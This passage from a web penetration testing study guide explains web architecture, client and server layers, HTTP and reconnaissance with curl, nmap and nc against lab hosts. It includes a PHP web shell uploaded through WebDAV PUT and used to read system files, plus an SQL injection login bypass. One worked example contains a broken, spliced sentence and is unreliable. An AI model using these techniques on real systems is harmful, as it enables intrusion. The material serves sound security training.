bug in the application code. It is a feature of the server that nobody
intended to expose.

Variations:

- `--upload-file -` reads the body from standard input, which is how you send
  a payload you generated without writing it to disk.
- `-T hello.txt` is the short form of `--upload-file`.
- `-X PUT --data-binary @hello.txt` does the same thing with an explicit
  method, which is useful when you want to add headers.

Mistakes:

- Assuming a `PUT` that returns 200 wrote the file. Check with a `GET` or a
  directory listing. Some servers return 200 and discard the body.
- Forgetting the trailing slash. Without it the server may treat the last
  path segment as the filename and overwrite something.

**Worked example.** On page 30 the course uploads
`/usr/share/webshells/php/simple-backdoor.php` to `/uploads/` and then loads
`Index of /uploads`, which lists `simple-backdoor.php` with a size of 328
bytes and a timestamp of `2023-07-25 23:23`. Two threats in one chain: file
upload placed the file, and the directory listing confirmed it. Neither
required a vulnerability in the application's own code. Both came from the
server's configuration.

**Lab question angle.** Expect a question that describes a behaviour and asks
which threat it is. A page that reflects a search term into HTML is XSS. A
login that accepts `' OR 1=1` is SQL injection. A form that changes a
password without asking for the old one is CSRF. Expect a second question
that asks which threat is behind an `Allow` header listing `PUT`. The answer
is file upload, through WebDAV.

**Why it works and how defenders stop it.** Each threat works because a
feature trusted its input or its caller. Defenders stop them with the same
short list from block 3.4: validate input, encode output, check authorization
on the server, disable unused methods, keep components patched, and put a WAF
in front as a backstop rather than as the control.

**Memory aid.** Twelve threats, four homes: browser, input handling, access
control, platform.

### 3.8 Web Application Architecture

**In one line.** Architecture is the list of parts and the way they talk, and
you need it because every vulnerability sits in one of those parts.

**Theory plus analogy.** The course defines web application architecture as
the structure and organization of the components and technologies used to
build a web application. It defines how the parts interact to deliver
functionality, handle requests and manage data. A good architecture gives
scalability, maintainability and security. Before assessing an application,
you need to know how it is built, because that knowledge tells you where to
look for vulnerabilities and misconfigurations.

Think of a car. You can drive without knowing what is under the bonnet, but
you cannot fix it. A mechanic knows that a noise at the front left is
suspension and a smell in the cabin is coolant. Web architecture is that map
for an application: which noise belongs to which part.

The technical detail is the seven components the course names. The user
interface is what the user sees. Client-side technologies are HTML, CSS and
JavaScript. Server-side technologies are the language and framework. Databases
store the data. Application logic is the rules. Web servers serve static files
and take the first request. Application servers run the code and talk to the
database.

The split that matters for testing is web server versus application server.
A web server such as Apache, Nginx or IIS handles the connection and serves
files. An application server runs the code. In small deployments they are the
same process. In large ones they are separate hosts, and the gap between them
is where a proxy, a cache or a misrouted request can be abused.

**How it works.**

1. The browser sends a request to the web server on port 80 or 443.
2. The web server decides whether the request is for a static file or for
   code.
3. Static files are returned directly. Code requests are passed to the
   application server.
4. The application server runs the logic, which may query the database.
5. The application server builds a response and hands it back to the web
   server.
6. The web server returns the response to the browser.

**Hands-on.** The architecture is visible in the response headers, because
each layer adds its own. One request can name three layers.

```bash
curl -s -I http://192.191.151.3/
```

Part by part:

- `-I` sends `HEAD` and prints only the headers.
- The URL is the lab host from pages 25 to 31.

Sample output, trimmed:

```text
HTTP/1.1 200 OK
Server: Apache
X-Powered-By: PHP/5.5.9-1ubuntu4.25
Set-Cookie: PHPSESSID=4kdjee8snv5s820pemr41p6973; path=/
Content-Type: text/html
```

How to read it: `Server: Apache` is the web server layer. `X-Powered-By: PHP`
is the application layer, and the version tells you the runtime. `Set-Cookie:
PHPSESSID` is the session layer, which means PHP's session handler is in use.
Three layers, one response, no scanning required.

Variations:

- `curl -s -I http://host/ | grep -i "^server\|^x-powered"` keeps only the
  two architecture lines.
- `nmap -sV -p 80,443 host` adds the network view and the TLS certificate.
- `whatweb -a 3 http://host/` adds the framework, the JavaScript libraries and
  the CMS, which is the rest of the architecture.

Mistakes:

- Assuming one host means one layer. A reverse proxy in front of an
  application server is common, and the `Server` header often names only the
  proxy.
- Assuming the version in the header is the version in use. Proxies rewrite
  headers, and some applications set them by hand.

**Worked example.** The architecture diagram on page 16 shows users and
clients on the left, a web server holding the application logic in the
middle, and a database on the right, with the frontend marked as HTML, CSS
and JavaScript. The lab host matches that picture exactly: Apache serves the
request, PHP runs the logic, MySQL sits behind it, and the browser renders
HTML. When the course later uploads a PHP file and executes it, the reason it
works is architectural. The uploads directory is served by the same web server
that runs PHP, so a file in that directory is not a file, it is code.

**Lab question angle.** Expect a question that names a component and asks
what it does. The web server serves static files and takes the first request.
The application server runs the logic. The database stores the data. Expect a
second question that asks why an uploaded PHP file executes. The answer is
that the upload directory sits inside the document root of a server that
executes PHP.

**Why it works and how defenders stop it.** Architecture works because each
layer has one job, and a flaw in one layer is contained by the next. Defenders
keep the layers separate: static files served by the web server, code run by
the application server, the database reachable only from the application
server, and upload directories outside the document root or with execution
disabled. When those separations collapse, a single upload becomes remote code
execution.

**Memory aid.** Browser, web server, application server, database. Four boxes,
and every bug lives in one of them.

### 3.9 Client-Side Technologies

**In one line.** The client side is HTML for structure, CSS for looks,
JavaScript for behaviour, and cookies for memory, and all of it runs on a
machine you do not control.

**Theory plus analogy.** The course defines client-side processing as
executing tasks and computations on the user's device, usually in the browser.
The client side is the user's end of the application, where the browser and
the interface live. It has a real limitation: it is not suitable for sensitive
or critical operations, because the user or a malicious actor can manipulate
it.

The four technologies are HTML, CSS, JavaScript, and cookies with local
storage. HTML is the markup that structures content and provides the
foundation for the layout. CSS defines presentation: colours, fonts, layout
and visual aspects. JavaScript adds interactivity, handles user events and
performs client-side validation. Cookies and local storage hold small amounts
of data in the browser, used for session management and preferences.

Think of a printed form. HTML is the boxes and the labels. CSS is the font and
the layout. JavaScript is a clerk who fills in today's date and checks that
you did not leave a field blank. Cookies are the carbon copy the clerk keeps.
You can change any of it before you hand it in, and the office cannot tell.

The technical detail that matters for testing is the last sentence. Client-side
validation is a convenience, not a control. If a form refuses a value in the
browser, the server still has to refuse it, because the browser is not the only
client. Every input validation test you will run is built on that fact: send
the request directly, skip the browser, and see whether the server cares.

**How it works.**

1. The server sends HTML.
2. The browser parses the HTML into a document tree.
3. It applies CSS to that tree to compute the layout.
4. It runs JavaScript, which can change the tree, the styles and the data.
5. It stores cookies and local storage values for later requests.
6. On the next request it sends the cookies back, and nothing else.

**Hands-on.** The fastest way to prove that client-side checks are not
controls is to send a request the browser would refuse. The module's login
form is the example.

```bash
curl -s -X POST http://demo.ine.local/login.php \
 -d "name=john&password=password" -o /dev/null -w "%{http_code}\n"
```

Part by part:

- `-X POST` sets the method. `curl` would infer `POST` from `-d`, and the
  course capture even prints a note saying so.
- `-d` sends the body as `application/x-www-form-urlencoded`, which is what an
  HTML form sends.
- `-o /dev/null` discards the body, and `-w` prints the status code.

Sample output from the module's capture:

```text
302
```

How to read it: the server answered `302 Found` with `Location: /index.php`
and set a `Name=John` cookie. The credentials were accepted. No browser was
involved, no JavaScript ran, and no client-side check had a chance to object.
That is the whole argument in one request.

Variations:

- `-d @data.json -H "Content-Type: application/json"` sends a JSON body
  instead of a form, which is how you test an API endpoint.
- `--data-urlencode "name=john doe"` encodes spaces and special characters
  correctly, which matters when a payload contains `&` or `+`.
- `-b "PHPSESSID=..."` adds a session cookie so you can test an authenticated
  action.

Mistakes:

- Believing a disabled button. The button is HTML, and HTML can be edited.
- Forgetting that `-d` changes the method to `POST`. If you need `PUT` with a
  body, say `-X PUT` explicitly.

**Worked example.** On page 37 the course logs in as admin with the payload
`admin' OR "1=1"; --` in the username field. The form has a password box and a
save-password prompt, and neither matters. The payload closes the quote,
makes the condition true, and comments out the rest of the query. The result
page shows `Admin Account`, a phone number, an address, and
`FLAG4_f370893e50bc4ef0ad9d574737e4d4c7`. The client side offered a form. The
server side trusted the string.

**Lab question angle.** Expect a question that asks where client-side
validation can be bypassed. The answer is anywhere, because the client is
under the attacker's control. Expect a second question that asks which
technology stores a session identifier. The answer is a cookie, and the
storage location is the browser, which is why the cookie must be `HttpOnly`.

**Why it works and how defenders stop it.** The client side works because it
makes applications fast and pleasant. It fails as a control because the user
owns the machine. Defenders accept that and duplicate every check on the
server: validate again, authorize again, and never send a secret the client
does not need. A cookie marked `HttpOnly` and `Secure` is the same idea
applied to storage.

**Memory aid.** HTML is the skeleton, CSS is the skin, JavaScript is the
muscle, cookies are the memory. All four live in the enemy's hands.

### 3.10 Server-Side Technologies

**In one line.** The server side is the web server, the application server,
the database server and the language, and it is the only side that can be
trusted.

**Theory plus analogy.** The course names three server components and one
language group. The web server receives and answers HTTP requests, hosts the
application's files, processes requests and sends responses. Examples are
Apache2, Nginx and Microsoft IIS. The application server runs the business
logic, processes requests, accesses databases and generates dynamic content.
The database server stores and manages the data, with MySQL, PostgreSQL, MSSQL
and Oracle as examples. Server-side scripting languages such as PHP, Python,
Java and Ruby handle the processing, interact with databases, perform
validations and generate content.

Think of a restaurant kitchen again, but with stations. The web server is the
pass, where plates leave. The application server is the line, where the
cooking happens. The database is the walk-in fridge. The language is the
recipe. A customer who reaches the pass has reached nothing. A customer who
reaches the walk-in has reached everything.

The technical detail is that each component has a different failure mode, and
the failure modes are what you test. A web server fails on configuration:
directory listing, allowed methods, default files, version banners. An
application server fails on code: injection, file inclusion, deserialization,
logic errors. A database fails on permissions: a web user with `FILE` rights
can read and write files on the host. The language fails on version: an
end-of-life runtime has public exploits.

**How it works.**

1. The web server accepts the connection and reads the request.
2. It maps the path to a file or to a handler.
3. A static file is returned. A dynamic path is passed to the language
   runtime.
4. The runtime executes code, which opens a database connection.
5. The database returns rows, and the code builds a response.
6. The web server adds its headers and sends the response.

**Hands-on.** The database layer is the one students skip, and it is the one
that turns a web bug into a host compromise. You cannot reach it directly from
outside, so you infer it from behaviour. The module's own scan shows the
front door.

```bash
sudo nmap -Pn -sS -sV -T4 demo.ine.local
```

Part by part:

- `-Pn` skips host discovery and treats the host as up, which is correct
  inside a lab where ICMP may be filtered.
- `-sS` is a TCP SYN scan. It is fast and does not complete the handshake.
- `-sV` probes the open port to identify the service and its version.
- `-T4` is the timing template. It is faster than the default and still
  reasonable on a lab network.
- `demo.ine.local` is the target hostname.

Sample output from the module:

```text
Nmap scan report for demo.ine.local (192.230.225.3)
Host is up (0.000028s latency).
Not shown: 999 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
MAC Address: 02:42:C0:E6:E1:03 (Unknown)
```

How to read it: one open port, port 80, running Apache 2.4.18 on Ubuntu. The
MAC address beginning `02:42:C0` is the signature of a Docker bridge network,
which tells you the target is a container. The database is not exposed, which
is correct architecture. You will reach it through the application, not
through the network.

Variations:

- `-p-` scans all 65535 ports, which is slower and finds services on unusual
  ports such as 8080 or 8443.
- `--script http-headers,http-methods` runs two NSE scripts that answer the
  web server questions directly.
- `-sC` runs the default script set, which includes a title grab and a
  robots.txt check.

Mistakes:

- Scanning only port 80. A second web server on 8080 is common in labs and in
  real estates.
- Reading `Apache httpd 2.4.18` as a vulnerability. It is a version. The
  finding comes when you match it to a known issue and prove the issue is
  reachable.

**Worked example.** The module's target exposes one service, Apache 2.4.18 on
Ubuntu, and the application behind it is PHP 5.5.9. The database is MySQL,
inferred from the PHP session handler and the application behaviour. The
architecture is therefore the simple one: one host, one web server, one
language, one database. That matters because it means a file upload lands on
the same host as the database, and a web shell on that host can read the
database files directly. On a segmented architecture the same upload would be
worth far less.

**Lab question angle.** Expect a question that names a component and asks
which tool identifies it. `nmap -sV` identifies the web server. A response
header identifies the language. An error message identifies the database. The
database engine is rarely visible from outside, so the answer is usually
"infer it from errors and behaviour". Expect a second question that asks why
the database should not be reachable from the internet. The answer is that it
has no business being there, and every exposed database is a direct path to
the data.

**Why it works and how defenders stop it.** The server side works because it
is the only side the user cannot edit. Defenders protect it by keeping the
layers apart: the database listens only on localhost or on a private network,
the web user has no shell and no file rights beyond its own directory, and the
runtime is patched. Each of those controls removes a step from the chain that
starts with a web bug and ends with the data.

**Memory aid.** Web server is the door, application server is the room,
database is the safe, language is the key.

### 3.11 Communication, Data Flow and Data Interchange

**In one line.** The client and server exchange HTTP messages, and the data
inside those messages is formatted so both ends can read it.

**Theory plus analogy.** The course describes the flow in four steps. Web
applications communicate over the internet using HTTP. When a user clicks a
link or submits a form, the client sends an HTTP request. The server processes
the request, interacts with the database if needed, performs the actions and
generates an HTTP response. The response goes back to the client, which
renders the content.

Data interchange is the process of exchanging data between different systems
so they can communicate and share information. It is fundamental to modern
computing because it lets diverse systems interoperate. It involves converting
data from one format to another so the receiver can use it, regardless of
differences in data structures, languages or operating systems.

Think of a shipping container. The goods inside can be anything, but the
container has a standard shape so every crane, ship and truck can handle it.
Data interchange formats are the container. JSON and XML are two standard
shapes, and REST and SOAP are two standard ways of sending them.

The technical detail is that the format is a contract, and contracts have
edges. A parser that accepts more than the contract allows is a vulnerability.
That is the root of XML external entity attacks, JSON deserialization flaws,
and parameter pollution. When you test a web application, you are often
testing the gap between what the parser accepts and what the developer
expected.

**How it works.**

1. The user acts, and the browser builds a request.
2. The request carries parameters in the URL, in the body, or in headers.
3. The server parses those parameters according to the content type.
4. The application logic uses them, often in a database query.
5. The result is serialized into HTML, JSON or XML.
6. The client parses the result and renders or uses it.

**Hands-on.** The content type is the contract, and it is visible in every
request. Sending the wrong one is a common way to find a parser that is more
forgiving than it should be.

```bash
curl -s -X POST http://demo.ine.local/login.php \
 -H "Content-Type: application/x-www-form-urlencoded" \
 -d "name=john&password=password" -o /dev/null -w "%{http_code}\n"
```

Part by part:

- `-H` adds a request header. Here it states the body format explicitly.
- `-d` supplies the body in that format.
- `-o /dev/null -w "%{http_code}\n"` reduces the output to the status code.

Sample output:

```text
302
```

How to read it: the server accepted a form-encoded body and answered with a
redirect, which means the parser understood the contract. If you change the
header to `application/json` and send the same body, a strict server returns
`400` or `415`, and a loose server returns `302` again. That difference is a
finding, because a parser that accepts two formats is a parser with two attack
surfaces.

Variations:

- `-H "Content-Type: application/json" -d '{"name":"john"}'` tests the JSON
  path, which is where deserialization bugs live.
- `-H "Content-Type: application/xml" -d '<user><name>john</name></user>'`
  tests the XML path, which is where external entity bugs live.
- `-H "Content-Type: text/plain"` is the cheapest test for a parser that
  ignores the header entirely.

Mistakes:

- Sending JSON without the header. Many frameworks fall back to form parsing
  and silently ignore the body, which looks like a rejection and is not.
- Assuming a `302` means success. Read the `Location` header. A redirect to
  the login page is a failure with a redirect.

**Worked example.** The module's login capture on page 28 shows the full
contract in one place: `Content-Length: 27`, `Content-Type:
application/x-www-form-urlencoded`, `upload completely sent off: 27 bytes`,
then `HTTP/1.1 302 Found` with `Location: /index.php`. Twenty-seven bytes is
exactly `name=john&password=password`. The server read the length, read the
type, parsed the body, checked the credentials, and redirected. Every one of
those steps is a place where a different input would produce a different
answer.

**Lab question angle.** Expect a question that asks which header tells the
server how to parse the body. The answer is `Content-Type`. Expect a second
question that asks what `Content-Length` is for. The answer is framing: it
tells the server how many bytes belong to this request, which is why a wrong
length truncates a payload or hangs a connection.

**Why it works and how defenders stop it.** Data interchange works because
both ends agree on a format. Defenders keep the agreement strict: one content
type per endpoint, a schema that rejects unknown fields, a parser with
external entities disabled, and a size limit on the body. Strictness is not
about style. It removes the ambiguity that an attacker needs.

**Memory aid.** HTTP is the truck. JSON and XML are the containers. REST and
SOAP are the shipping rules.

### 3.12 Security and External Technologies

**In one line.** Two more layers sit around the application: the security
technologies that protect it and the external services it depends on, and both
are part of your attack surface.

**Theory plus analogy.** The course names two security technologies.
Authentication and authorization mechanisms verify identity and control access
by role and permission. Encryption with SSL or TLS protects data in transit
between client and server. It then names two external technologies. Content
Delivery Networks distribute static content such as images, CSS files and
JavaScript libraries to servers worldwide, improving performance and
reliability. Third-party libraries and frameworks speed up development and
provide advanced features.

Think of a shop in a mall. The security technologies are the lock on the door
and the guard at the entrance. The external technologies are the suppliers and
the delivery company. You do not control the suppliers, but your shop depends
on them, and if a supplier sends you a bad batch, the problem is yours.

The technical detail is that third-party code is the most common source of
known vulnerabilities in a modern web application. A CMS is mostly plugins. A
JavaScript front end is mostly npm packages. A Java application is mostly
libraries. Each dependency is code you did not write, running with your
privileges, and each one has its own patch cycle. That is why "using
components with known vulnerabilities" is its own row in the threat table.

The CDN half matters for a different reason. A CDN terminates TLS and forwards
requests, so it can hide the origin server's real address and rewrite headers.
When you test a site behind a CDN, you are often testing the CDN's edge, not
the application. Finding the origin is a separate step, and it is a legitimate
one in a scoped engagement.

**How it works.**

1. The browser resolves the domain, often to a CDN edge.
2. The edge terminates TLS and forwards the request to the origin.
3. The origin runs the application, which loads its libraries and frameworks.
4. Authentication and authorization decide whether the request may proceed.
5. The response travels back through the edge, which may cache it.
6. The browser loads third-party scripts from their own origins.

**Hands-on.** The dependency layer is visible in the HTML, because every
script and stylesheet is a URL. One request lists them.

```bash
curl -s http://demo.ine.local/ | grep -oE 'src="[^"]+"|href="[^"]+"'
```

Part by part:

- `-s` hides the progress meter.
- `grep -oE` prints only the matched part, one per line.
- The pattern captures `src="..."` and `href="..."`, which is where scripts,
  stylesheets and links live.

Sample output shape:

```text
href="/css/bootstrap.min.css"
src="/js/jquery-3.4.1.min.js"
src="/js/app.js"
```

How to read it: each line is a dependency. A path on the same host is
first-party code. A full URL to another domain is third-party code, and it
runs with the page's privileges. The version in the filename, such as
`jquery-3.4.1`, is a fingerprint you can check against known issues.

Variations:

- `grep -oE 'https?://[^"]+'` lists only external origins, which is the
  third-party list.
- `curl -s http://host/ | grep -c "<script"` counts script tags, which is a
  crude size measure for the JavaScript surface.
- `whatweb -a 3 http://host/` names the libraries and their versions without
  reading the HTML by hand.

Mistakes:

- Treating a CDN as a security control. A CDN absorbs load and can absorb some
  attacks, but it does not fix an injection flaw.
- Ignoring first-party libraries. A bundled jQuery is still jQuery, and its
  version still matters.

**Worked example.** The module's WordPress section is the practical version of
this block. WordPress core is small; the plugins and themes are where the
vulnerabilities are. The course's methodology says to enumerate the themes and
plugins and their versions before scanning, because a plugin with a known
issue is the fastest route in. That is the external technology layer being
tested directly, and it is why WPScan exists.

**Lab question angle.** Expect a question that asks why third-party components
are a risk. The answer is that they are code you did not write, running with
your privileges, on someone else's patch schedule. Expect a second question
that asks what TLS protects. The answer is data in transit, and only that.

**Why it works and how defenders stop it.** External technologies work
because they save time and money, and they fail because they are invisible.
Defenders keep a software bill of materials, pin versions, scan dependencies,
and remove what is unused. For the CDN, they restrict origin access to the
CDN's address ranges so the origin cannot be reached directly. Both controls
are about knowing what you depend on.

**Memory aid.** Locks and guards protect the shop. Suppliers stock it. You own
the bad batch.

### 3.13 The Architecture Diagram

**In one line.** The diagram on page 16 is the whole module in one picture:
users on the left, a web server in the middle, a database on the right, and
two arrows that carry everything.

**Theory plus analogy.** The slide draws four things. Users and clients on the
left, marked as the browser. A frontend block marked HTML, CSS and JS, which
is what users see and interact with. A web server block marked as containing
the web app logic in PHP, JS, Python and Java. A database block on the right.
Two arrows connect the client to the server: a request going in and a response
coming out, both over HTTP or HTTPS.

Think of a post office. You write a letter and hand it to the counter. The
counter does not read it, it routes it. The sorting office decides where it
goes. The archive stores the record. You get a reply through the same chain in
reverse. Each step has one job, and the letter is the only thing that travels.

The technical detail is the direction of trust. The client is untrusted. The
web server is semi-trusted, because it faces the internet. The application
server is trusted. The database is the most trusted, and it should be the
least reachable. Every architecture decision is about keeping that gradient
intact, and every serious web compromise is a collapse of that gradient.

**How it works.**

```text
+------------------------------------------------------------+
| USERS / CLIENTS      browser on any device                 |
+------------------------------------------------------------+
             | 1 request via HTTP/HTTPS
             v
+------------------------------------------------------------+
| FRONTEND             HTML, CSS, JavaScript                 |
+------------------------------------------------------------+
             | 2 request for code or data
             v
+------------------------------------------------------------+
| WEB SERVER           Apache, Nginx, IIS                    |
+------------------------------------------------------------+
             | 3 runs application logic
             v
+------------------------------------------------------------+
| APPLICATION SERVER   PHP, Python, Java, Ruby               |
+------------------------------------------------------------+
             | 4 query
             v
+------------------------------------------------------------+
| DATABASE             MySQL, PostgreSQL, MSSQL, Oracle      |
+------------------------------------------------------------+
```

Read it top to bottom for a request, and bottom to top for a response. The
frontend box is the only one the user can edit, because it runs in the
browser. The other four run on hardware the user cannot touch.

**Hands-on.** The diagram is testable. Each layer leaves a mark, and the marks
are what you collect during recon. One request collects three of them.

```bash
curl -s -D - -o /dev/null http://192.191.151.3/ \
 | grep -iE "^(server|x-powered-by|set-cookie|content-type)"
```

Part by part:

- `-D -` prints the response headers.
- `-o /dev/null` discards the body.
- `grep -iE` filters with an extended regular expression, case-insensitively.
- The pattern keeps four headers, one per architecture layer.

Sample output:

```text
Server: Apache
X-Powered-By: PHP/5.5.9-1ubuntu4.25
Set-Cookie: PHPSESSID=4kdjee8snv5s820pemr41p6973; path=/
Content-Type: text/html
```

How to read it against the diagram: `Server` is the web server box.
`X-Powered-By` is the application server box. `Set-Cookie` with a `PHPSESSID`
name is the session layer inside the application server. `Content-Type:
text/html` says the response is for the frontend box. The database leaves no
header, which is exactly right: it should be invisible from outside.

Variations:

- `curl -s -D - -o /dev/null http://host/ | grep -i "via\|x-cache"` detects a
  CDN or reverse proxy, which adds a layer the diagram does not show.
- `curl -s -D - -o /dev/null http://host/ | grep -i "x-aspnet\|x-runtime"`
  detects a framework, which narrows the application server.
- `nmap -sV -p 3306,5432,1433 host` checks whether the database is exposed,
  which is the architecture failure worth reporting first.

Mistakes:

- Assuming the diagram is the deployment. A real estate may have a load
  balancer, a WAF, a cache and three application servers behind one name.
- Assuming the database is on the same host. In the lab it usually is. In
  production it usually is not, and that changes what a web shell is worth.

**Worked example.** The lab host fits the diagram exactly. Apache answers on
port 80. PHP 5.5.9 runs the logic. MySQL holds the data. The frontend is
`simple-backdoor.php` to `/uploads/` and requests it with
`?cmd=cat+/etc/*release`, the response contains the host's own
`/etc/os-release`. That is the
application server box executing code the user supplied, which is the
diagram's step 3 turned against itself.

**Lab question angle.** Expect a question that shows the diagram and asks
which component holds the business logic. The answer is the application
server. Expect a second question that asks which component should never be
reachable from the internet. The answer is the database.

**Why it works and how defenders stop it.** The layered design works because
each layer can enforce one thing well. Defenders keep the layers on separate
hosts or separate network segments, restrict the database to the application
server's address, and make the web server serve files it cannot execute. When
the layers collapse onto one host, as they do in the lab, a single web bug
reaches everything.

**Memory aid.** Client, frontend, web server, application server, database.
Five boxes, one gradient of trust.

### 3.14 How a Browser Renders a Page

**In one line.** The browser downloads HTML, parses it into a tree, applies
styles, runs JavaScript, and paints the result, and every one of those steps
is a place where an attacker's input can end up.

**Theory plus analogy.** The course shows two diagrams. The first is a
five-step render flow: the user visits an address and requests a resource, the
server provides the HTML file with JavaScript, the JavaScript is downloaded to
the browser, the browser executes it, and the browser renders the page. The
second shows the parsers: the HTML parser builds the DOM, the CSS parser builds
the style rules, and the JavaScript engine runs code that modifies the page.

Think of building a house from a kit. The HTML is the parts list and the
assembly order. The CSS is the paint and the finish schedule. JavaScript is a
worker who can move walls after they are built. The browser is the builder,
and it follows the instructions in the order it receives them.

The technical detail is that the DOM is a live tree, and JavaScript can change
it after the page loads. That is why cross-site scripting is dangerous: the
attacker's script does not need to be in the original HTML. It only needs to
reach the DOM, and the browser will treat it as part of the page, with the
page's origin and the page's cookies.

The second detail is that the parser is forgiving. HTML parsers accept
malformed markup and repair it. That forgiveness is a security property,
because two parsers can disagree about what a document means. A filter that
reads the HTML one way and a browser that reads it another way is the basis of
a whole family of bypasses.

**How it works.**

```text
1. user visits a web address
   requests a resource from the server
        |
        v
2. server provides the HTML file with JS
        |
        v
3. JS is downloaded to the browser
        |
        v
4. JS is executed by the browser
        |
        v
5. browser renders the web page for the client
```

The parser view of step 5:

```text
  HTML -----> HTML Parser -----> DOM
                                  |
  CSS  -----> CSS Parser ------> style rules
                                  |
                                  v
                         +------------------+
                         | JavaScript Engine|
                         | runs code, edits |
                         | the DOM          |
                         +------------------+
```

**Hands-on.** You can watch the difference between the server's HTML and the
browser's DOM with one command and one look. `curl` shows the HTML. The
browser shows the DOM after JavaScript has run.

```bash
curl -s http://demo.ine.local/ | grep -c "<script"
```

Part by part:

- `-s` hides the progress meter.
- `grep -c` counts matching lines instead of printing them.
- The pattern counts opening script tags.

Sample output shape:

```text
3
```

How to read it: three script tags means the page does work in the browser. If
the count is zero, the page is server-rendered and `curl` shows you everything
the browser sees. If the count is high, the page builds itself after load, and
`curl` shows only the skeleton. That distinction decides which tool you use
next: `curl` for server-rendered pages, a proxy or a browser for
client-rendered ones.

Variations:

- `curl -s http://host/ | grep -oE 'src="[^"]+\.js"'` lists the script files,
  which is where the interesting logic lives.
- `curl -s http://host/ | grep -i "noscript"` finds a fallback block, which
  often reveals what the JavaScript was supposed to do.
- A proxy such as Burp Suite or OWASP ZAP shows the DOM after execution and
  lets you edit it, which is the only reliable way to test a single-page app.

Mistakes:

- Testing a JavaScript-heavy page with `curl` alone. You will miss every
  endpoint the page calls after load.
- Assuming the DOM equals the HTML. It does not, and the difference is where
  DOM-based cross-site scripting lives.

**Worked example.** The CTF 1 pages are server-rendered. The login form posts
to `/login`, the profile page takes a `name` parameter, and the file viewer
takes a `file` parameter. Every one of those is visible in `curl` output,
which is why the whole CTF can be solved from the command line. The module
still uses a browser for the flags, because a browser is faster for reading a
page, but the requests are identical.

**Lab question angle.** Expect a question that asks where client-side
JavaScript runs and why that matters. The answer is in the browser, on the
user's machine, which means the user can change it and an attacker can inject
into it. Expect a second question that asks what the DOM is. The answer is the
browser's live tree of the page, which JavaScript can modify after load.

**Why it works and how defenders stop it.** The render pipeline works because
each stage is independent and fast. Defenders stop injection at the last
stage, output encoding, because that is the only stage where they know the
context: HTML text, an attribute, a URL, or a script block. A single generic
filter cannot know the context, which is why context-aware encoding is the
control and blacklist filtering is not.

**Memory aid.** Parse, style, script, paint. Four stages, and injection only
needs to survive the first.

### 3.15 HTTP: The Protocol

**In one line.** HTTP is a stateless, text-based, application layer protocol
that runs over TCP and exists so a browser and a server can exchange
resources.

**Theory plus analogy.** The course defines HTTP as a stateless application
layer protocol used for transmitting resources such as web application data,
running on top of TCP. It was designed for communication between web browsers
and web servers. It uses the client-server model, with the browser as client
and the server as server. Resources are identified by a URL or URI. HTTP has
two versions, 1.0 and 1.1, and 1.1 is the most widely used because it can
reuse the same connection and request multiple URIs over it.

Think of a postal service with no memory. Every letter is complete on its own:
it carries the address, the sender, the instructions and the contents. The
post office does not remember your last letter. If you want a reply to make
sense in context, you have to include the context yourself.

The technical detail has four parts worth separating. Stateless means the
server keeps no memory of previous requests, so state lives in cookies or
tokens. Application layer means HTTP sits above TCP and below the application,
and it assumes TCP has already delivered the bytes in order. Text-based means
the message is human-readable ASCII lines, which is why you can type a request
by hand. Runs over TCP means the connection is reliable and ordered, and the
default ports are 80 for HTTP and 443 for HTTPS.

The version difference is examined more often than it looks. HTTP/1.0 opens a
new TCP connection for every request. HTTP/1.1 keeps the connection open by
default and adds the `Host` header, which is what allows one IP address to
serve many websites. That single header is why virtual host enumeration
exists, and why a request to an IP address with the wrong `Host` can return a
completely different site.

**How it works.**

1. The client resolves the hostname to an IP address.
2. It opens a TCP connection to port 80 or 443.
3. It sends a request: a method, a path, a version, headers, and maybe a body.
4. The server parses the request and produces a status code, headers and a
   body.
5. The client reads the response and closes or reuses the connection.
6. In HTTP/1.1 the connection stays open for the next request.

**Hands-on.** The protocol is text, so you can speak it without a browser. The
simplest possible request is one line plus one header.

```bash
printf 'GET / HTTP/1.1\r\nHost: 192.191.151.3\r\n\r\n' | nc 192.191.151.3 80
```

Part by part:

- `printf` writes the exact bytes, including the carriage returns and line
  feeds. This matters: HTTP needs `\r\n`, not just `\n`.
- `GET / HTTP/1.1` is the request line: method, path, version.
- `Host: 192.191.151.3` is the only header HTTP/1.1 requires.
- The empty line at the end is the blank line that ends the headers.
- `nc` opens a raw TCP connection and sends those bytes.

Sample output shape:

```text
HTTP/1.1 200 OK
Date: Tue, 25 Jul 2023 22:51:47 GMT
Server: Apache
X-Powered-By: PHP/5.5.9-1ubuntu4.25
Content-Type: text/html
Content-Length: 4408

<!DOCTYPE html>
```

How to read it: the first line is the status line, and `200 OK` means the
request was understood and answered. The headers follow, then a blank line,
then the body. Everything after the blank line is the resource. You have just
spoken HTTP by hand, which is the clearest proof that it is a text protocol.

Variations:

- `printf 'HEAD / HTTP/1.1\r\nHost: host\r\n\r\n' | nc host 80` asks for
  headers only.
- `printf 'OPTIONS * HTTP/1.1\r\nHost: host\r\n\r\n' | nc host 80` asks what
  the server supports.
- `openssl s_client -connect host:443 -quiet` does the same over TLS, which is
  how you speak HTTP to an HTTPS port.

Mistakes:

- Using `\n` instead of `\r\n`. Some servers tolerate it and some hang, and a
  hang looks like a network problem.
- Forgetting the `Host` header on HTTP/1.1. A compliant server answers `400
  Bad Request`, and the error is confusing if you do not expect it.

**Worked example.** The module's first capture on page 25 is `curl -v
http://192.191.151.3/`. The verbose output prints the request lines with `>`
and the response lines with `<`, which is the same conversation the `nc`
command above produces, with the framing made visible. The response is `200
OK`, `Server: Apache`, `X-Powered-By: PHP/5.5.9-1ubuntu4.25`, `Content-Length:
4408`. That is the entire protocol in six lines.

**Lab question angle.** Expect a question that asks what stateless means for
HTTP. The answer is that the server keeps no memory between requests, so the
client must send identity every time. Expect a second question that asks which
HTTP version added connection reuse and the `Host` header. The answer is 1.1.

**Why it works and how defenders stop it.** HTTP works because it is simple
and text-based, which makes it easy to implement and easy to debug. That same
simplicity is why it is easy to attack: every field is a string you can
change. Defenders add structure on top, with strict parsing, header
validation, request size limits, and a WAF that rejects malformed messages
before the application sees them.

**Memory aid.** Stateless, text, over TCP, port 80. Four facts, and the rest
of the module follows from them.

### 3.16 The Shape of an HTTP Message

**In one line.** A request and a response have the same shape: a start line,
headers, a blank line, and an optional body, and the blank line is what
separates the instructions from the content.

**Theory plus analogy.** The course shows the request shape as a request line,
then headers, then a blank line, then the message body, with `\r\n` after each
line. It then explains the control characters: `\r` is carriage return and
moves the cursor to the beginning of the line, `\n` is line feed and moves the
